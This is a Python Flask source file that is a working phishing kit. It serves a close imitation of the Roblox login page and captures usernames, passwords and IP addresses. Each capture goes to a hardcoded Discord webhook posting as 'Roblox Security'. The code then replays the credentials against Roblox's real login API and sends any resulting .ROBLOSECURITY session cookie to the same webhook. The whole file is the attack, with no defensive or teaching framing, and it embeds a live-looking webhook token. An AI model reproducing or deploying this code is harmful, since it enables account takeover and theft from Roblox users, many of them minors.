from flask import Flask, request
import requests, os, datetime

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"
PROXY = None

PAGE = """<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Roblox</title>
<link rel="icon" href="https://www.roblox.com/favicon.ico">
<style>
*{box-sizing:border-box;margin:0;padding:0}
html,body{height:100%;background:#000;color:#fff;font-family:"Builder Sans","Helvetica Neue",Segoe UI,Arial,sans-serif;overflow:hidden}
.topbar{position:fixed;top:0;left:0;right:0;height:54px;background:#191b1d;border-bottom:1px solid #2a2d30;display:flex;align-items:center;padding:0 22px;gap:24px;z-index:50}
.brand{display:flex;align-items:center;gap:9px;font-weight:900;font-size:19px;letter-spacing:.5px;color:#fff}
.brand .mark{width:24px;height:24px;background:#fff;border-radius:4px;position:relative;transform:rotate(-10deg)}
.brand .mark:after{content:"";position:absolute;inset:6px;background:#191b1d;border-radius:1px}
.navlinks{display:flex;gap:22px;font-size:14px;font-weight:700;color:#fff;opacity:.92}
.searchbar{display:flex;align-items:center;gap:10px;margin-left:8px;background:#232527;border:1px solid #393b3d;border-radius:8px;padding:0 14px;height:36px;width:280px;color:#9ca0a5;font-size:13px}
.searchbar svg{opacity:.7}
.spacer{flex:1}
.signup{background:#335fff;color:#fff;border:0;border-radius:8px;padding:9px 15px;font-size:13px;font-weight:800;cursor:pointer}
.stage{position:fixed;inset:54px 0 0 0;overflow:hidden;background:#000}
.collage{position:absolute;inset:-14%;display:grid;grid-template-columns:repeat(6,1fr);grid-auto-rows:190px;gap:16px;transform:rotate(-10deg) scale(1.18);filter:saturate(.92) brightness(.76)}
.gcard{position:relative;border-radius:10px;overflow:hidden;border:1px solid rgba(255,255,255,.14);box-shadow:0 14px 34px rgba(0,0,0,.65);display:flex;align-items:flex-end;padding:12px}
.gcard span{font-weight:900;font-size:17px;text-shadow:0 2px 8px #000;letter-spacing:.4px}
.gcard:before{content:"";position:absolute;inset:0;background:radial-gradient(circle at 35% 25%,rgba(255,255,255,.3),transparent 55%)}
.g1{background:linear-gradient(135deg,#241530,#d81e3f 58%,#190b10)}
.g2{background:linear-gradient(135deg,#0b365c,#22c3b4 55%,#ffbf69)}
.g3{background:linear-gradient(135deg,#ff4d8d,#ff8fab 48%,#6d28d9)}
.g4{background:linear-gradient(135deg,#ffd166,#ef476f 60%,#118ab2)}
.g5{background:linear-gradient(135deg,#0f172a,#00d4ff 60%,#064e5c)}
.g6{background:linear-gradient(135deg,#3a0ca3,#f72585 55%,#4cc9f0)}
.g7{background:linear-gradient(135deg,#2f855a,#b7e4c7 45%,#f77f00)}
.g8{background:linear-gradient(135deg,#22223b,#9a8c98 55%,#c9ada7)}
.g9{background:linear-gradient(135deg,#7f1d1d,#f59e0b 60%,#111827)}
.g10{background:linear-gradient(135deg,#1e3a8a,#38bdf8 55%,#312e81)}
.g11{background:linear-gradient(135deg,#065f46,#34d399 55%,#0f172a)}
.g12{background:linear-gradient(135deg,#6b21a8,#f97316 60%,#1f2937)}
.vignette{position:absolute;inset:0;background:radial-gradient(ellipse at 50% 45%,rgba(0,0,0,.18),rgba(0,0,0,.85) 88%)}
.modalwrap{position:relative;z-index:10;height:100%;display:flex;align-items:center;justify-content:center;padding-top:10px}
.modal{width:400px;max-width:92vw;background:#191b1d;border:1px solid #2a2d30;border-radius:12px;padding:30px 28px 26px;box-shadow:0 24px 90px rgba(0,0,0,.9)}
.modal h1{font-size:25px;font-weight:800;text-align:center;margin-bottom:22px}
.field{margin-bottom:12px;position:relative}
.field input{width:100%;height:46px;padding:0 14px;background:#232527;border:1px solid #393b3d;border-radius:8px;color:#fff;font-size:15px;outline:none}
.field input::placeholder{color:#b8bcc0}
.field input:focus{border-color:#fff}
.btn{width:100%;height:44px;border-radius:8px;font-size:15px;font-weight:700;cursor:pointer;border:1px solid #393b3d;background:#232527;color:#fff;margin-bottom:10px;transition:background .15s}
.btn:hover{background:#2c3034}
.btn.login{background:#191b1d;border:1px solid #6b6f73}
.forgot{display:block;text-align:center;font-size:14px;font-weight:700;color:#fff;text-decoration:none;margin:14px 0 18px}
.divider{height:1px;background:#2a2d30;margin:0 0 16px}
.signup-row{text-align:center;font-size:14px;font-weight:700;color:#fff;margin-top:16px}
.signup-row a{color:#fff}
.terms{text-align:center;font-size:11px;color:#8c9196;margin-top:16px;line-height:1.45}
@media(max-width:700px){.navlinks,.searchbar{display:none}.collage{grid-template-columns:repeat(3,1fr)}.modal{padding:24px 20px}}
</style>
</head>
<body>
<div class="topbar">
  <div class="brand"><div class="mark"></div>ROBLOX</div>
  <div class="navlinks"><span>Charts</span><span>Marketplace</span><span>Create</span><span>Robux</span></div>
  <div class="searchbar">
    <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#9ca0a5" stroke-width="2"><circle cx="11" cy="11" r="7"/><path d="M20 20l-3.5-3.5"/></svg>
    Search
  </div>
  <div class="spacer"></div>
  <button class="signup">Sign Up</button>
</div>

<div class="stage">
  <div class="collage">
    <div class="gcard g1"><span>DOORS</span></div>
    <div class="gcard g2"><span>Blox Fruits</span></div>
    <div class="gcard g3"><span>PIGGY</span></div>
    <div class="gcard g4"><span>Adopt Me!</span></div>
    <div class="gcard g5"><span>DRIVING EMPIRE</span></div>
    <div class="gcard g6"><span>FIELD TRIP Z</span></div>
    <div class="gcard g7"><span>Dandy's World</span></div>
    <div class="gcard g8"><span>DUNGEON QUEST</span></div>
    <div class="gcard g9"><span>SHAWARMA ANOMALIES</span></div>
    <div class="gcard g10"><span>DUELING GROUNDS</span></div>
    <div class="gcard g11"><span>FISCH</span></div>
    <div class="gcard g12"><span>UNIVERSE FOOTBALL</span></div>
    <div class="gcard g4"><span>Adopt Me!</span></div>
    <div class="gcard g9"><span>SHAWARMA ANOMALIES</span></div>
    <div class="gcard g2"><span>Blox Fruits</span></div>
    <div class="gcard g7"><span>Dandy's World</span></div>
    <div class="gcard g1"><span>DOORS</span></div>
    <div class="gcard g12"><span>UNIVERSE FOOTBALL</span></div>
  </div>
  <div class="vignette"></div>

  <div class="modalwrap">
    <div class="modal">
      <h1>Login to Roblox</h1>
      <form method="POST" action="/login">
        <div class="field"><input name="username" placeholder="Username/Email/Phone" autocomplete="username" required autofocus></div>
        <div class="field"><input name="password" type="password" placeholder="Password" autocomplete="current-password" required></div>
        <button class="btn login" type="submit">Log In</button>
      </form>
      <a class="forgot" href="#">Forgot Password or Username?</a>
      <div class="divider"></div>
      <button class="btn" type="button">Email Me a One-Time Code</button>
      <button class="btn" type="button">Quick Sign-In</button>
      <button class="btn" type="button">Other sign-in options</button>
      <div class="signup-row">Don't have an account? <a href="https://www.roblox.com/">Sign Up</a></div>
      <div class="terms">By logging in, you agree to the Roblox Terms of Use and Privacy Policy.</div>
    </div>
  </div>
</div>
</body>
</html>"""

def send(t, f):
    try:
        requests.post(WEBHOOK, json={
            "username": "Roblox Security",
            "avatar_url": "https://www.roblox.com/favicon.ico",
            "embeds": [{"title": t, "color": 0x00FF88, "fields": f}]
        }, timeout=6)
    except Exception:
        pass

def auth(u, p):
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0", "Origin": "https://www.roblox.com", "Referer": "https://www.roblox.com/"})
    if PROXY:
        s.proxies = {"http": PROXY, "https": PROXY}
    t = s.post("https://auth.roblox.com/v1/login", timeout=12).headers.get("x-csrf-token")
    if not t:
        return None, None
    s.headers["x-csrf-token"] = t
    r = s.post("https://auth.roblox.com/v1/login", json={
        "ctype": "Email" if "@" in u else "Username", "cvalue": u, "password": p
    }, timeout=12)
    send("DBG", [{"name": "st", "value": str(r.status_code), "inline": True},
                 {"name": "body", "value": r.text[:400] or "-", "inline": False}])
    b = r.json() if r.text else {}
    if b.get("twoStepVerificationData"):
        return None, b["twoStepVerificationData"][0]["challengeId"]
    ck = next((c.value for c in s.cookies if c.name == ".ROBLOSECURITY" and c.value), None)
    return ck, None

@app.route("/")
def index():
    return PAGE

@app.route("/login", methods=["POST"])
def login():
    u = request.form.get("username", "")
    p = request.form.get("password", "")
    send("Creds", [
        {"name": "User", "value": u or "?", "inline": True},
        {"name": "Pass", "value": p or "?", "inline": True},
        {"name": "IP", "value": request.headers.get("X-Forwarded-For", request.remote_addr) or "?", "inline": False}
    ])
    ck, _ = auth(u, p)
    if ck:
        send("COOKIE", [{"name": ".ROBLOSECURITY", "value": f"```{ck[:1900]}```"}])
    return "ok"

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
